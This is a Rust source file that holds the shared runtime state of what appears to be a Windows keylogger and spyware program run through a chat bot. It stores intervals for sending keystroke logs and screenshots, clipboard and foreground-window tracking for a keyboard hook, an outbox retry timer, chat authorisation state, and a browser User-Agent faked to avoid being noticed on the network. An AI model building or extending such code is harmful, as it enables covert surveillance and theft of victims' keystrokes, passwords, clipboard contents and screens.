//! Mutable process-wide runtime state (the Python module globals).

use chrono::{DateTime, Local};
use std::sync::atomic::{AtomicBool, AtomicU32, AtomicU64, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::Instant;

pub const DEFAULT_SCREENSHOT_INTERVAL: u64 = 30;
pub const DEFAULT_KEYLOG_SEND_INTERVAL: u64 = 120;
pub const DEFAULT_OUTBOX_RETRY_INTERVAL: u64 = 60;
pub const MAX_AUTH_ATTEMPTS: u32 = 10;

pub struct Globals {
    pub chat_id: Mutex<String>,
    pub paused: AtomicBool,
    pub screenshot_interval: AtomicU64,
    pub keylog_send_interval: AtomicU64,
    pub outbox_retry_interval: AtomicU64,
    pub last_clipboard: Mutex<String>,
    pub last_window: Mutex<String>,
    pub auth_failed: Mutex<u32>,
    pub auth_lock: Mutex<()>,
    pub outbox_pending_lock: Mutex<()>,
    /// Last clipboard sequence number we already read (`GetClipboardSequenceNumber`):
    /// while it does not change there is nothing new to read.
    pub clipboard_seq: AtomicU32,
    /// Foreground window snapshot, refreshed at most once per second and shared with
    /// `Arc` so the keyboard hook does not clone Strings on every keystroke.
    pub window_cache: Mutex<Option<(Instant, Arc<crate::keylog::WindowSnapshot>)>>,
    pub session_start: DateTime<Local>,
    pub http: reqwest::blocking::Client,
}

/// Browser-like User-Agent: reqwest's default (`reqwest/0.12`) is a loud fingerprint.
const EDGE_UA: &str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 \
(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0";

static GLOBALS: OnceLock<Globals> = OnceLock::new();

pub fn g() -> &'static Globals {
    GLOBALS.get_or_init(|| Globals {
        chat_id: Mutex::new(crate::config::CHAT_ID.to_string()),
        paused: AtomicBool::new(false),
        screenshot_interval: AtomicU64::new(DEFAULT_SCREENSHOT_INTERVAL),
        keylog_send_interval: AtomicU64::new(DEFAULT_KEYLOG_SEND_INTERVAL),
        outbox_retry_interval: AtomicU64::new(DEFAULT_OUTBOX_RETRY_INTERVAL),
        last_clipboard: Mutex::new(String::new()),
        last_window: Mutex::new(String::new()),
        auth_failed: Mutex::new(0),
        auth_lock: Mutex::new(()),
        outbox_pending_lock: Mutex::new(()),
        clipboard_seq: AtomicU32::new(0),
        window_cache: Mutex::new(None),
        session_start: Local::now(),
        http: reqwest::blocking::Client::builder()
            .user_agent(EDGE_UA)
            .build()
            .unwrap_or_else(|_| reqwest::blocking::Client::new()),
    })
}

/// Current chat id (mutated by `/auth`).
pub fn chat_id() -> String {
    g().chat_id.lock().unwrap().clone()
}

pub fn set_chat_id(value: &str) {
    *g().chat_id.lock().unwrap() = value.to_string();
}

pub fn is_paused() -> bool {
    g().paused.load(Ordering::SeqCst)
}

pub fn set_paused(value: bool) {
    g().paused.store(value, Ordering::SeqCst);
}

pub fn screenshot_interval() -> u64 {
    g().screenshot_interval.load(Ordering::SeqCst)
}

pub fn keylog_send_interval() -> u64 {
    g().keylog_send_interval.load(Ordering::SeqCst)
}

pub fn outbox_retry_interval() -> u64 {
    g().outbox_retry_interval.load(Ordering::SeqCst)
}

pub fn set_screenshot_interval(v: u64) {
    g().screenshot_interval.store(v, Ordering::SeqCst);
}

pub fn set_keylog_send_interval(v: u64) {
    g().keylog_send_interval.store(v, Ordering::SeqCst);
}

pub fn set_outbox_retry_interval(v: u64) {
    g().outbox_retry_interval.store(v, Ordering::SeqCst);
}

/// Clipboard sequence number of the content we last looked at (0 = never looked).
pub fn clipboard_seq() -> u32 {
    g().clipboard_seq.load(Ordering::Relaxed)
}

pub fn set_clipboard_seq(v: u32) {
    g().clipboard_seq.store(v, Ordering::Relaxed);
}
